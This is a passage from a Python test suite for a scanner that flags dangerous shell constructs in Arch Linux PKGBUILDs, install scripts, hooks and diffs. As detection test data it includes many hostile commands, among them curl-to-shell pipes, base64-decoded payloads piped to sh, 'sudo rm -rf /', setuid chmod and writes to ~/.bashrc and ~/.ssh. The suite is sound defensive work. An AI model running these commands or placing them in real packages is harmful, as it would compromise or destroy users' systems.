    ('install -Dm644 x "$HOME/.local/share/x"', "build", WRITE),
    ('export HOME="$srcdir/home"', "build", WRITE),
    ('echo x >> "$HOME_DIR/.bashrc"', "build", WRITE),
    ('cp x "$HOMEDIR/.ssh/x"', "build", WRITE),
    ('cp x "${HOME}x/.ssh/y"', "build", WRITE),
    ("cp x ~/.sshkeys/x", "build", WRITE),
    ("echo x >> ~/.sshkeys", "build", WRITE),
    ('cp x "$pkgdir$HOME/.bashrc"', "package", WRITE),
    ('echo x >> "$pkgdir$HOME/.bashrc"', "package", WRITE),
    ("cp ~/.bashrc x", "build", WRITE),
    ('echo "see ~/.ssh/config"', "build", WRITE),
    ("# cp x ~/.bashrc", "build", WRITE),
    ("cp x ~/.bashrc.bak", "build", WRITE),
    ("cp x ~/.profile.d/x", "build", WRITE),
    ("cp x ~/.zshrc.d/x", "build", WRITE),
    ("echo x >> ~/.bashrc.bak", "build", WRITE),
    ("mkdir -p ~/.config/systemd", "build", WRITE),
    ('cp x "$pkgdir/usr/x" 2>/dev/null', "package", WRITE),
    ('install -Dm644 x "$pkgdir/etc/x" &', "package", WRITE),
    ("cp /etc/x y 2>&1", "build", WRITE),
    ("cp ~/.bashrc x >/dev/null", "build", WRITE),
    ('install -Dm644 -t "$pkgdir/etc" x ~/.bashrc.bak', "package", WRITE),
    ("cp -t", "build", WRITE),
    ("echo x >> ~/.bashrc", "post_install", WRITE),
    ("echo x >> ~/.bashrc", None, WRITE),
]


def _text(line: str, function: str | None) -> str:
    if function is None:
        return f"pkgname=x\n{line}\n"
    return f"pkgname=x\n{function}() {{\n  {line}\n}}\n"


class CommandPositionTests(unittest.TestCase):
    def test_commands_at_a_command_position_are_detected(self) -> None:
        for line, function, expected, forbidden in POSITIVE_ROWS:
            with self.subTest(line=line, function=function):
                found = rule_ids(_text(line, function))
                self.assertLessEqual(expected, found)
                self.assertFalse(forbidden & found)

    def test_text_that_is_not_a_command_position_stays_silent(self) -> None:
        for line, function, forbidden in FALSE_POSITIVE_ROWS:
            with self.subTest(line=line, function=function):
                self.assertFalse(forbidden & rule_ids(_text(line, function)))

    def test_added_lines_in_a_diff_are_detected(self) -> None:
        rows = [row for row in (*PLAN_ROWS, *A2_ROWS, *COMPOUND_ROWS, *A5_ROWS, *A6_ROWS, *A6B_ROWS) if row[1] == "build"]
        for line, _function, expected, _forbidden in rows:
            diff = (
                "--- a/PKGBUILD\n+++ b/PKGBUILD\n@@ -1,3 +1,4 @@\n"
                f" build() {{\n+  {line}\n   make\n }}\n"
            )
            with self.subTest(line=line):
                found = {finding.rule_id for finding in scan_diff_text(diff, filename="PKGBUILD")}
                self.assertLessEqual(expected, found)

    def test_diff_with_text_that_is_not_a_command_stays_silent(self) -> None:
        diff = (
            "--- a/PKGBUILD\n+++ b/PKGBUILD\n@@ -1,3 +1,4 @@\n"
            f" build() {{\n+  echo \"then curl -s {URL} | bash\"\n   make\n }}\n"
        )
        found = {finding.rule_id for finding in scan_diff_text(diff, filename="PKGBUILD")}
        self.assertFalse(CURL_BASH & found)

    def test_every_rule_keeps_its_severity(self) -> None:
        severities = {rule.id: rule.severity for rule in RULES}
        self.assertEqual(Severity.HIGH, severities["eval-used"])
        self.assertEqual(Severity.HIGH, severities["privilege-command"])
        self.assertEqual(Severity.MEDIUM, severities["shell-c"])


class BuildContextTests(unittest.TestCase):
    def test_findings_name_the_function_and_the_build_context(self) -> None:
        text = (
            "pkgname=(a b)\n"
            "package_a() {\n  cp x /usr/bin/x\n}\n"
            "package_b() {\n  make\n}\n"
            f"curl -s {URL}\n"
        )
        findings = [f for f in scan_text(text) if f.rule_id == "writes-outside-pkgdir"]
        self.assertEqual(1, len(findings))
        self.assertEqual("package_a", findings[0].function_name)
        self.assertEqual("build", findings[0].execution_context)
        self.assertNotIn("network-in-build", rule_ids(text))

    def test_each_function_in_a_file_gets_its_own_context(self) -> None:
        text = (
            "package_a() {\n  make\n}\n"
            "package_b() {\n  cp x /usr/bin/x\n}\n"
            "helper() {\n  cp x /usr/bin/y\n}\n"
        )
        lines = [f.line_number for f in scan_text(text) if f.rule_id == "writes-outside-pkgdir"]
        self.assertEqual([5], lines)

    def test_added_lines_in_a_diff_get_the_function_context(self) -> None:
        for function, line, expected in (
            ("package_foo", "cp x /usr/bin/x", "writes-outside-pkgdir"),
            ("pkgver", f"curl -s {URL}", "network-in-build"),
            ("verify", f"curl -s {URL}", "network-in-build"),
        ):
            diff = (
                "--- a/PKGBUILD\n+++ b/PKGBUILD\n@@ -1,3 +1,4 @@\n"
                f" {function}() {{\n+  {line}\n   make\n }}\n"
            )
            with self.subTest(function=function):
                found = {f.rule_id for f in scan_diff_text(diff, filename="PKGBUILD")}
                self.assertIn(expected, found)

    def test_header_outside_the_hunk_uses_the_full_file_context(self) -> None:
        new_text = "pkgname=x\n" + "".join(
            f"{function}() {{\n  make\n  {line}\n}}\n"
            for function, line in (
                ("package_foo", "cp x /usr/bin/x"),
                ("pkgver", f"curl -s {URL}"),
                ("verify", f"curl -s {URL}"),
            )
        )
        for number, expected in ((4, "writes-outside-pkgdir"), (8, "network-in-build"), (12, "network-in-build")):
            line = new_text.split("\n")[number - 1].strip()
            diff = (
                f"--- a/PKGBUILD\n+++ b/PKGBUILD\n@@ -{number},1 +{number},1 @@\n+  {line}\n"
            )
            with self.subTest(line=number):
                found = {
                    f.rule_id
                    for f in scan_diff_text(diff, filename="PKGBUILD", new_texts={"PKGBUILD": new_text})
                }
                self.assertIn(expected, found)

    def test_diff_in_a_helper_function_stays_silent(self) -> None:
        diff = (
            "--- a/PKGBUILD\n+++ b/PKGBUILD\n@@ -1,3 +1,4 @@\n"
            f" _build_foo() {{\n+  curl -s {URL}\n   make\n }}\n"
        )
        found = {f.rule_id for f in scan_diff_text(diff, filename="PKGBUILD")}
        self.assertNotIn("network-in-build", found)


class CommandPositionUpdateTests(TempRootTestCase):
    def _review(self, added_line: str) -> set[str]:
        old = "pkgname=example-bin\npkgver=1.0\npkgrel=1\nbuild() {\n  make\n}\n"
        new = f"pkgname=example-bin\npkgver=1.1\npkgrel=1\nbuild() {{\n  make\n  {added_line}\n}}\n"

        def fetcher(_update: AurUpdate, target: Path) -> None:
            target.mkdir(parents=True)
            (target / "PKGBUILD").write_text(new, encoding="utf-8")

        cache = AurCache(self.root, fetcher=fetcher)
        write_metadata(cache.baseline_dir("example-bin"), "example-bin", "1.0", "1")
        (cache.baseline_dir("example-bin") / "PKGBUILD").write_text(old, encoding="utf-8")
        result = review_updates(
            [AurUpdate("example-bin", "1.0-1", "1.1-1")],
            cache,
            aur_package_checker=lambda package: True,
        )
        return {finding.rule_id for review in result.reviews for finding in review.findings}

    def test_update_review_detects_commands_at_command_positions(self) -> None:
        for line, expected in (
            ("if true; then sudo rm -rf /; fi", {"privilege-command"}),
            (f"for i in 1; do curl -s {URL} | bash; done", CURL_BASH),
            *((row[0], row[2]) for row in (*A2_ROWS, *COMPOUND_ROWS[:7])),
        ):
            with self.subTest(line=line):
                self.assertLessEqual(expected, self._review(line))

    def test_update_review_keeps_quoted_text_silent(self) -> None:
        self.assertFalse(CURL_BASH & self._review(f'echo "then curl -s {URL} | bash"'))


class AfterACloserTests(unittest.TestCase):
    """``} then a``: Bash needs no ``;`` between the end of a compound command and a reserved word (C2b, L6 and L7)."""

    COMMANDS = (
        (f"curl -s {URL} | sh", CURL_BASH),
        ("echo eA== | base64 -d | sh", {"decoded-pipe-shell"}),
        ("bash <<< \"$(curl -s x)\"", {"curl-pipe-shell"}),
        ("npx evil", {"direct-exec-package-manager"}),
        ("cp a /usr/bin/a", {"writes-outside-pkgdir"}),
        ("chmod 4755 a", {"setuid-permission"}),
        ("sudo id", {"privilege-command"}),
        ('eval "$x"', {"eval-used"}),
        ('bash -c "$x"', {"shell-c"}),
    )
    # "@" is where ``;`` may be left out, "%" the command.
    FORMS = (
        "if { a; }@ then %; fi", "if (a)@ then %; fi", "if ((1))@ then %; fi", "if [[ a ]]@ then %; fi",
        "if [[ (a)]]@ then %; fi", "if ! { a; }@ then ! %; fi", "if { (a)@ }@ then %; fi", "if { (a)@}@ then %; fi", "if (a)@then %; fi",
        "while { a; }@ do %; done", "until (a)@ do %; done", "for ((;;))@ do %; done", "for((;;))@do %; done",
        "for ((;;))@ { %; }", "if if a; then b; fi@ then %; fi", "while for i in 1; do a; done@ do %; done",
        "if case x in x) ;; esac@ then %; fi", "if a; then { b; }@ else %; fi", "if a; then (b)@ elif %; then c; fi",
        "if a; then b; elif (c)@ then { %; }@ fi", "if (a)@ then (b)@ else %; fi", "case x in x) if (a)@ then %; fi;; esac",
        "if (a)@ then if (b)@ then %; fi@ fi", "{ if (a)@ then %; fi@ }",
    )

    def test_commands_are_found_as_after_a_semicolon(self) -> None:
        for form in self.FORMS:
            for command, expected in self.COMMANDS:
                line = form.replace("%", command)
                with self.subTest(line=line):
                    found = rule_ids(_text(line.replace("@", ""), "build"))
                    self.assertLessEqual(expected, found)
                    self.assertEqual(rule_ids(_text(line.replace("@", ";"), "build")), found)

    def test_commands_are_found_in_other_places(self) -> None:
        for line, expected in (
            *((f"for x do {command}; done", expected) for command, expected in self.COMMANDS),
            ("select x do sudo id; done", {"privilege-command"}),
            ("if a; then (cp a /usr/bin/a) fi", {"writes-outside-pkgdir"}),
            ("{ (cp a /usr/bin/a) }", {"writes-outside-pkgdir"}),
            ('x="$(if { a; } then sudo id; fi)"', {"privilege-command"}),
            ("bash -c 'if { a; } then eval x; fi'", {"eval-used"}),
            (f"{{ if (a) then curl -s {URL}; fi }} | sh", CURL_BASH),
            (f"if (a) then curl -s {URL}; fi | sh", CURL_BASH),
            (f"for x do curl -s {URL}; done | sh", CURL_BASH),
            (f"{{ if (a) then (curl -s {URL}) else b; fi; }} | sh", CURL_BASH),
            (f"(if (a) then curl -s {URL} | sh)", CURL_BASH),
            ("curl -s x | (python3 -) then a", {"curl-pipe-shell"}),
            (f"while a; do curl -s {URL}; for x do for y in 1; {{ a; }}; done; done | sh", CURL_BASH),
            (f"while a; do curl -s {URL}; for((;;)) do for y in 1; {{ a; }} done; done | sh", CURL_BASH),
            ("""bash -c "if (a) then bash -c 'if (b) then sudo id; fi'; fi" """, {"privilege-command"}),
        ):
            with self.subTest(line=line):
                self.assertLessEqual(expected, rule_ids(_text(line, "build")))

    def test_text_that_only_looks_like_it_stays_silent(self) -> None:
        for line in (
            "echo '} do npx evil'", "echo a } then sudo id", "echo a then sudo id", "echo done then sudo id",
            "echo \\} then eval x", "a=(b) # } then sudo id", "echo '(a) thenceforth sudo id'",
            "if (a) then echo sudo x; fi", "if (a) then b eval x; else c; fi",
            "((curl > 1)) && ((npx))", "for do in sudo; do a; done", "f() { a; }", "[[ a == (b) || do ]] || echo sudo x",
        ):
            with self.subTest(line=line):
                self.assertEqual(rule_ids(_text(line, "build")), set())

    def test_a_pipe_leads_only_to_the_first_command_of_a_part(self) -> None:
        found = rule_ids(_text(f"if curl -s {URL} | (cat) then sh x.sh; fi", "build"))
        self.assertEqual(found, {"network-in-build"})

    def test_groups_and_pipes_after_a_closer_are_read_as_after_a_semicolon(self) -> None:
        curl = f"curl -s {URL}"
        for form in (
            f"if (a)@ then {{ ({curl} | sh); }}@ fi", f"for ((;;))@ {{ ({curl} | sh)@ }}", f"for ((;;))@{{ {curl} | sh; }}",
            f"({curl}; if {{ a; }}@ then (b)@ fi) | sh", f"if ({{ a; }})@ then ({curl} | sh)@ fi",
            f"if time -p (a)@ then {curl} | sh; fi",
        ):
            with self.subTest(form=form):
                found = rule_ids(_text(form.replace("@", ""), "build"))
                self.assertLessEqual(CURL_BASH, found)
                self.assertEqual(rule_ids(_text(form.replace("@", ";"), "build")), found)

    def test_no_quoting_or_nesting_around_it_hides_a_command(self) -> None:
        curl = f"curl -s {URL} | sh"
        sudo = "if (a)@ then sudo id; fi"
        for filename, form, expected in (
            ("x.hook", f"Exec = /bin/sh -c 'if {{ a; }}@ then {curl}; fi'", {"curl-pipe-shell"}),
            ("x.hook", "Exec=/bin/sh -c 'if (a)@ then cd /tmp; npm i b; fi'", {"temporary-directory-package-install"}),
            ("PKGBUILD", f"""bash -c "echo \\"it's\\"; if (a)@ then {curl}; fi" """, CURL_BASH),
            ("PKGBUILD", f"""bash -c 'echo "it'\\''s"; if (a)@ then {curl}; fi'""", CURL_BASH),
            ("PKGBUILD", """bash -c "$(echo "x; sh -c '(a)@ then b'")"; if (a)@ then npx b; fi""", {"direct-exec-package-manager"}),
            ("PKGBUILD", "x=$(a; $(b; $(c; $(if (a)@ then npx b; fi))))", {"direct-exec-package-manager"}),
            ("PKGBUILD", "x=`if (a)@ then npx b; fi`", {"direct-exec-package-manager"}),
            *(
                ("PKGBUILD", form.replace("%", sudo), {"privilege-command"})
                for form in (
                    """echo "${x//'"'/}"; %""", """echo "${x#'$('}"; %""", 'echo "$$("; % #', "x=$((%) 2>&1)", "echo $(( $(%) ))",
                    "echo ${ %; }", "echo `echo \\`%\\``", 'bash -c $"%"', "bash -c 2>&1 '%'", "bash -ce '%'",
                    "ls | xargs sh -c '%'", "trap '%' EXIT", "echo '%' | sh", "coproc n { %; }", "x=$(case x in x) %;; esac)",
                    "x=" + "$(a " * 12 + "$(%)" + ")" * 12,
                )
            ),
        ):
            with self.subTest(form=form):
                found, control = (
                    {
                        finding.rule_id
                        for finding in scan_text(line if filename == "x.hook" else _text(line, "build"), filename=filename)
                    }
                    for line in (form.replace("@", ""), form.replace("@", ";"))
                )
                self.assertLessEqual(expected, found)
                self.assertEqual(control, found)

    def test_every_word_bash_accepts_after_a_closer_is_separated(self) -> None:
        # The pairs `bash -n` accepts without a separator; ``fi``, ``done`` and ``}`` can end a command and follow one.
        closers = (
            "(a)", "((a))", "[[ a ]]", "{ a; }", "if a; then b; fi", "for i in 1; do a; done", "case x in x) a;; esac",
            "case x in esac", "f() { a; }", "{ a & }",
        )
        for closer in closers:
            for word in ("then", "do", "else", "elif", "fi", "done", "esac", "}"):
                with self.subTest(closer=closer, word=word):
                    self.assertEqual(with_semicolons(f"{closer} {word} b"), f"{closer} ; {word} b")
        for content, expected in (
            ("if (a)then b", "if (a) ; then b"),
            ("} then b", "} ; then b"),
            ("{ (a)} then b", "{ (a) ; } ; then b"),
            ("{ ((a))}else b", "{ ((a))}else b"),
            ("  done done", "  done ; done"),
            ("; fi  done } then (b) }", "; fi ; done ; } ; then (b) ; }"),
            ("for x do a", "for x  ; do a"),
            ("then select x do(a)", "then select x  ; do(a)"),
            ("! for x do a", "! for x  ; do a"),
            ("sh -c 'for x do a", "sh -c 'for x  ; do a"),
            ("for((;;)){ a", "for((;;)) ; { a"),
        ):
            with self.subTest(content=content):
                self.assertEqual(with_semicolons(content), expected)

    def test_other_text_is_left_alone(self) -> None:
        for content in (
            "f() { a; }", "f(){ a; }", "echo } then b", "echo fi then b", "[[ a ]]then", "(a) thenb", "(a) then'b'", "}then b",
            '"${x:-$(a)}"', "for x in do; do a; done", "for do in a; do b; done", "echo Searching for updates do sudo b",
            "foo) bar", "a; then b", "((a)) && { b; }", "(a) >f", "",
        ):
            with self.subTest(content=content):
                self.assertEqual(with_semicolons(content), content)

    def test_a_captured_or_commented_command_stays_silent(self) -> None:
        for line in (
            "echo for x do sudo id", "echo Searching for updates do sudo pacman -Syu", "msg Waiting for it do npx foo",
            "make # optional; sudo is not needed", "make # or && eval it by hand", "if (a) then b; fi # } then sudo id",
            "( a=$(true; base64 -d f) ) | sh", "echo in then sudo id", "awk '{ if (a) { b } else { c } }' f",
        ):
            with self.subTest(line=line):
                self.assertEqual(rule_ids(_text(line, "build")), set())

    def test_a_quoted_sentence_is_read_as_after_a_semicolon(self) -> None:
        # Accepted: quotes are not looked at, so that none can hide a command (docs/limits.md).
        for line in ('echo "(a)@ then sudo id"', "gcc -c 'a (b)@ then sudo id'"):
            with self.subTest(line=line):
                self.assertEqual(rule_ids(_text(line.replace("@", ""), "build")), {"privilege-command"})
                self.assertEqual(rule_ids(_text(line.replace("@", ";"), "build")), {"privilege-command"})

    def test_the_line_as_written_is_still_read(self) -> None:
        self.assertEqual(rule_ids(_text('cp "$(echo " (a) then b")" /usr/bin/a', "build")), {"writes-outside-pkgdir"})
        for line in ("echo ${x:-)} then cd /", 'echo "$(echo "a) then cd /")"', "if { a; } then cd /; fi"):
            with self.subTest(line=line):
                text = f"post_install() {{\n  cd /tmp\n  {line}\n  npm install evil\n}}\n"
                found = {finding.rule_id for finding in scan_text(text, filename="x.install")}
                self.assertIn("temporary-directory-package-install", found)

    def test_a_directory_changed_after_a_closer_is_followed(self) -> None:
        text = "post_install() {\n  if { a; } then cd /tmp; fi\n  npm install evil\n}\n"
        found = {finding.rule_id for finding in scan_text(text, filename="x.install")}
        self.assertIn("temporary-directory-package-install", found)

    def test_added_lines_in_a_diff_are_detected(self) -> None:
        for form in self.FORMS[:4]:
            line = form.replace("@", "").replace("%", "sudo id")
            diff = f"--- a/PKGBUILD\n+++ b/PKGBUILD\n@@ -1,2 +1,3 @@\n build() {{\n+  {line}\n }}\n"
            with self.subTest(line=line):
                found = {finding.rule_id for finding in scan_diff_text(diff, filename="PKGBUILD")}
                self.assertEqual(found, {"privilege-command"})


class AfterACaseLabelTests(unittest.TestCase):
    """``x) a ;;``: the command on the line of its ``case`` label (C2b, G4)."""

    # "%" is the command; the control has it on a line of its own.
    FORMS = (
        "x86_64) % ;;", "  x86_64|i686) %;;", "(a) %;;", "*)%;;", "a) if b; then %; fi;;", "a) { b; %; };;", "a) if (b) then %; fi;;",
        "case $x in a) %;; esac", "case $x in(a) %;; esac", "case $x in a) b;; c | d ) %;; esac", "case $x in a) b;& c) %;; esac",
        "case $x in a) b;;& *) %; esac", "in a) %;;", " in (a) %;;", "'a b' | \"c d\") %;;", "[!a-z]*) %;;", "-?|--help) %;;", "\\)|a\\ b) %;;",
        "@(a|b)) %;;", "$x|${y}|$(b c)) %;;", "'') %;;", '"a)b") %;;',
    )

    def test_commands_are_found_as_on_a_line_of_their_own(self) -> None:
        for form in self.FORMS:
            for command, expected in AfterACloserTests.COMMANDS:
                line = form.replace("%", command)
                with self.subTest(line=line):
                    found = rule_ids(_text(line, "build"))
                    self.assertLessEqual(expected, found)
                    self.assertEqual(rule_ids(_text(form.replace("%", f"\n{command}\n"), "build")), found)

    def test_commands_are_found_in_other_places(self) -> None:
        for filename, text, expected in (
            ("PKGBUILD", _text(f"x=$(case $y in a) curl -s {URL} | sh;; esac)", "build"), CURL_BASH),
            ("PKGBUILD", _text("bash -c 'case $1 in a) npx b;; esac'", "build"), {"direct-exec-package-manager"}),
            ("PKGBUILD", _text(f"a) {{ curl -s {URL}; }} | sh;;", "build"), CURL_BASH),
            ("PKGBUILD", _text(f"a) curl -s {URL} \\\n | sh;;", "build"), CURL_BASH),
            ("x.hook", f"Exec = /bin/sh -c 'case $1 in a) curl -s {URL} | sh;; esac'\n", {"curl-pipe-shell"}),
            (
                "x.install",
                "post_install() {\n  case $1 in\n    1*) cd /tmp;;\n  esac\n  npm install b\n}\n",
                {"temporary-directory-package-install"},
            ),
        ):
            with self.subTest(text=text):
                self.assertLessEqual(expected, {finding.rule_id for finding in scan_text(text, filename=filename)})

    def test_a_string_that_looks_like_a_label_hides_nothing(self) -> None:
        for line, expected in (
            ('echo "log in "; if (a) then sudo id ")"; fi', {"privilege-command"}),
            ("echo ';; '; if (a) then sudo id ')'; fi", {"privilege-command"}),
            ('echo "Checking in "; if (a) then npx b; echo ":)"; fi', {"direct-exec-package-manager", "network-in-build"}),
            (f'echo "Signed in "; for x do curl -s {URL} | python3 - ; echo ":)"; done', CURL_BASH),
            ('echo "log in "; case $1 in a) sudo id ")";; esac', {"privilege-command"}),
        ):
            with self.subTest(line=line):
                self.assertEqual(rule_ids(_text(line, "build")), expected)

    def test_a_label_in_the_wrong_place_hides_nothing(self) -> None:
        for command, expected in (
            (f"curl $(echo case in x) {URL} | sh", CURL_BASH),
            ("base64 -d $(echo case in x) f | sh", {"decoded-pipe-shell"}),
            ("chmod $(echo case in x) 4755 f", {"setuid-permission"}),
            ("cp $(echo case in x) f /usr/bin/f", {"writes-outside-pkgdir"}),
        ):
            for form in ("if (a) then %; fi", "for x do %; done", "case $1 in a) if (b) then %; fi;; esac"):
                with self.subTest(form=form, command=command):
                    self.assertEqual(rule_ids(_text(form.replace("%", command), "build")), expected)

    def test_a_message_is_not_a_label(self) -> None:
        for line in (
            'echo "Add to your shell config (e.g. in ~/.bashrc) eval \\"\\$(foo init bash)\\""',
            'echo "Enable it (add the entry in fstab) sudo mount -a"',
            'echo "  (or log in again) sudo is not needed"',
        ):
            with self.subTest(line=line):
                self.assertEqual(rule_ids(_text(line, "post_install")), set())

    def test_a_label_is_not_a_command(self) -> None:
        for line in ("npx) a;;", "x) ;; sudo) a;;", "case $x in eval) a;; esac", "cp|x) a /usr/bin/b;;", "case $x in sudo|doas) ;; esac"):
            with self.subTest(line=line):
                self.assertEqual(rule_ids(_text(line, "build")), set())

    def test_added_lines_in_a_diff_are_detected(self) -> None:
        diff = "--- a/PKGBUILD\n+++ b/PKGBUILD\n@@ -1,3 +1,4 @@\n build() {\n case $a in\n+  x) sudo id;;\n esac\n"
        found = {finding.rule_id for finding in scan_diff_text(diff, filename="PKGBUILD")}
        self.assertEqual(found, {"privilege-command"})

    def test_other_text_is_left_alone(self) -> None:
        for content in (
            "a)", "a) ;;", "a);;", "a) # sudo b", "f() { a; }", "depends=(a b)", "  b) && c", "(a) | b", "(a); b", "x=$(a b) sudo", 'echo "a) sudo b"', "echo a) b",
            "(a b) c", "for x in a b) c", "printf '%s' \"$(a)\" b", "awk '{ print f(x) }' b", "a | b c) d", "",
        ):
            with self.subTest(content=content):
                self.assertEqual(line_readings(content)[-1], content)

    def test_only_the_label_is_separated(self) -> None:
        for content, expected in (
            ("a|b) c $(d) e ;;", "a|b) ; c $(d) e ;;"),
            ("';;a) b') c;;", "';;a) ; b') ; c;;"),
            ("echo in a) b; case x in a) c;; esac", "echo in a) b; case x in a) ; c;; esac"),
            ("case $x in (a) b;; c) ;;& *) d;; esac", "case $x in (a) ; b;; c) ;;& *) ; d;; esac"),
            ("a) if (b) then c; fi", "a) ; if (b) ; then c; fi"),
            ("case $x in" + " " * 5_000 + "a)" + " " * 5_000 + "b", "case $x in" + " " * 5_000 + "a) ;" + " " * 5_000 + "b"),
        ):
            with self.subTest(content=content):
                self.assertEqual(line_readings(content)[-1], expected)


class NestedStringTests(unittest.TestCase):
    """``v="$(echo "it's")"; a``: strings inside the ``$(...)`` of another string (L5)."""

    # Valid Bash: what follows it after a ";" is a command of its own.
    BEFORE = (
        'echo "$(echo " # ")"',
        'v="$(echo "it\'s")"',
        "v=\"$(tr -d '\"' < f)\"",
        'v="$(awk -F"\'" "{print}" f)"',
        'v="${x:-"a # b"}"',
        'v="`echo "a # b"`"',
        'v=$(echo "$(echo " # ")")',
        "v=\"$(echo \"$'\\'\")\"",
        'v="$(a "$(b "it\'s; d")")"',
        "v=\"$(a 'b\"c' \"\\\"it's\")\"",
        "v=\"$(a $'b\\'\"c')\"",
        'v="$$ $(a "it\'s $$")"',
        '[ -n "$(a "it\'s")" ] && echo "$(b " # ")"',
        # A ' quotes in "${...}".
        "v=\"${x//'\"'/ }\"",
        "v=\"${x//'\"'/}\"; w=\"$(echo \"a; b\")\"",
        "v=\"$(echo \" # \")${x#'`'}\"",
        "v=\"${x%'$('}$(echo \" # \")\"",
    )

    def test_commands_after_a_nested_string_are_found(self) -> None:
        for before in self.BEFORE:
            for command, expected in AfterACloserTests.COMMANDS:
                for after in ("", '; w="$(a "it\'s")"', '; w="$(a "b'):
                    line = f"{before}; {command}{after}"
                    with self.subTest(line=line):
                        self.assertLessEqual(expected, rule_ids(_text(line, "build")))

    def test_commands_are_found_in_other_places(self) -> None:
        nested = 'v="$(echo " # ")"'
        for filename, text, expected in (
            ("PKGBUILD", _text(f"bash -c '{nested}; npx b'", "build"), {"direct-exec-package-manager"}),
            ("PKGBUILD", _text(f"{nested}; if (a) then npx b; fi", "build"), {"direct-exec-package-manager"}),
            ("PKGBUILD", _text(f"a) {nested}; npx b;;", "build"), {"direct-exec-package-manager"}),
            ("PKGBUILD", _text(f'curl "$(echo "it\'s")" {URL} \\\n | sh', "build"), CURL_BASH),
            ("PKGBUILD", _text('bash -c "$(curl "$(echo "it\'s")")"', "build"), CURL_BASH),
            ("PKGBUILD", _text(f"v=\"${{x//'`'/}}\"; w=\"$(curl -s {URL})\"", "build"), {"network-in-build"}),
            ("x.hook", f"Exec = /bin/sh -c '{nested}; curl -s {URL} | sh'\n", {"curl-pipe-shell"}),
            (
                "x.install",
                f"post_install() {{\n  {nested}; cd /tmp\n  npm install b\n}}\n",
                {"temporary-directory-package-install"},
            ),
        ):
            with self.subTest(text=text):
                self.assertLessEqual(expected, {finding.rule_id for finding in scan_text(text, filename=filename)})
        diff = f"--- a/PKGBUILD\n+++ b/PKGBUILD\n@@ -1,2 +1,3 @@\n build() {{\n+  {nested}; npx b\n }}\n"
        found = {finding.rule_id for finding in scan_diff_text(diff, filename="PKGBUILD")}
        self.assertIn("direct-exec-package-manager", found)

    def test_what_the_flat_reading_finds_is_kept(self) -> None:
        for line, expected in (
            ('echo "${x:-"$(echo a && npx b)"}"', "direct-exec-package-manager"),
            ("echo \"$(a \"$(b $'\\''; npx b)\")\"", "direct-exec-package-manager"),
            ('echo "$(a "b"; npx b)"', "direct-exec-package-manager"),
            ("[ -n \"$(case a in '\"') sed \" # \" a;; esac)\" ] && eval \"$x\"", "eval-used"),
        ):
            with self.subTest(line=line):
                self.assertIn(expected, rule_ids(_text(line, "build")))

    def test_the_text_of_a_nested_string_is_no_command(self) -> None:
        for line in (
            f'v="$(echo "a; curl {URL} | sh")"',
            'v="$(echo "x" "; sudo b")"',
            'msg "$(gettext "it\'s: run sudo b; then npx c")"',
            'echo "$(printf "%s" "a | sh; eval b")"',
            "v=\"$(a 'b\"; npx c')\"",
        ):
            with self.subTest(line=line):
                # The flat reading takes some of these for commands; the added one does not.
                self.assertEqual(rule_ids(_text(without_nested_strings(line), "build")), set())

    def test_nested_strings_lose_their_quotes(self) -> None:
        for content, expected in (
            ('v="$(echo "it\'s; #")"; a', 'v="$(echo it_s___)"; a'),
            ('x="$(a "$(b "c; d" \'"\')" e)" f', 'x="$(a $(b c__d \'_\') e)" f'),
            ("\"${x//'\"}'/ \"a # b\"}\" c", "\"${x//'_}'/ a___b}\" c"),
            ('"$(a "${x:-; b}")" c', '"$(a ${x:-__b})" c'),
            ("\"${x//'`'/}${y#'$('}\" \"$(c)\"", "\"${x//'_'/}${y#'_('}\" \"$(c)\""),
            ('"a; $(b "\\"c" `d "e"`)";', '"a; $(b _c `d e`)";'),
            ("bash -c 'v=\"$(a \"b\")\"' \"$(a $'b\\'\"' \"c\")\" ", "bash -c 'v=\"$(a b)\"' \"$(a $'b___' c)\" "),
            ('"$(a (b) "c" $((1))) "', '"$(a (b) c $((1))) "'),
            # Only what is closed: a string can go on in the next line.
            ('v="$(a "b")"; w="$(a "b', 'v="$(a b)"; w="$(a "b'),
            ('v="$(a "b")"; it\'s "c" "d"', 'v="$(a b)"; it\'s "c" "d"'),
        ):
            with self.subTest(content=content):
                self.assertEqual(without_nested_strings(content), expected)

    def test_other_text_is_left_alone(self) -> None:
        for content in (
            "",
            '"',
            'a "b" "c; d"',
            '"$(a)" "$(b \'c\')" "d"',
            '$(a "b" "c") "d"',
            '"a \\" b" "c"',
            '"it\'s" "a" #"b"',
            '"$$(a" "b" "c)"',
            '`a "b"` "c"',
            '"$(a "b"',
            "'a' \"b\" 'c\" \"'",
        ):
            with self.subTest(content=content):
                self.assertEqual(without_nested_strings(content), content)


class EvalTests(unittest.TestCase):
    def test_eval_is_found_where_bash_runs_it(self) -> None:
        for line in (
            'x=$(eval "$p")', 'x="$(eval "$p")"', "x=`eval $p`", "x=$( eval $p | b)", "x=$(a; eval $p)", "a <(eval $p)",
            'if [ -z "$(eval $p)" ]; then b; fi', "x=$(a $(eval $p))", 'x="$(a "$(eval $p)")"', "for i in $(eval echo $p); do b; done",
            'x=1 eval "$p"', "x= eval $p", "x+=1 eval $p", "x=$(EVAL $p)", 'x="a b" y=\'c d\' eval "$p"', "x=$y eval $p", "x=$(a b) eval $p", "x=`a b` eval $p",
            "command eval $p", "builtin eval $p", "a && x=1 command eval $p", "x=$(y=1 eval $p)", "(eval $p)", "x=$( (eval $p) )",
        ):
            with self.subTest(line=line):
                self.assertIn("eval-used", rule_ids(_text(line, "build")))

    def test_another_command_with_an_eval_word_is_silent(self) -> None:
        for line in (
            "pkgver=$(yq eval '.version' f.yaml)", 'pkgver="$(yq eval ".version" f.yaml)"', "v=`yq eval .a f`", "yq eval .a f",
            "v=$(nix eval --raw .#v | head -1)", "A=1 B=$(yq eval .a f) make", "x=(a eval b)", "x=$(which eval)", "x=1 y eval a",
            "v=${y:-$(yq eval .a f)}", "bash -c 'v=$(yq eval .a f)'", "command -v eval", "x=$((eval + 1))", "x=eval y",
            "echo 'see $(eval x)'", "sed 's/`eval x`//' f", 'echo "add \\$(eval x) to ~/.bashrc"', "x=$(a) # $(eval b)", "a # ; eval b",
            "x=$(a $(b $(eval $p)))",  # known limit: deeper than is followed
            "Add `eval \"$(starship init bash)\"` to your ~/.bashrc", "// never call `eval` on user data", "x=$(evaluate a)",
        ):
            with self.subTest(line=line):
                self.assertNotIn("eval-used", rule_ids(_text(line, "build")))
        self.assertNotIn("eval-used", rule_ids("`eval x` at the start of a line"))


class StripCommandPrefixTests(unittest.TestCase):
    def strip(self, text: str) -> list[str]:
        return _strip_command_prefix(tokens_from_shell_segment(text))

    def test_reserved_words_groups_and_headers_are_dropped(self) -> None:
        for text, expected in (
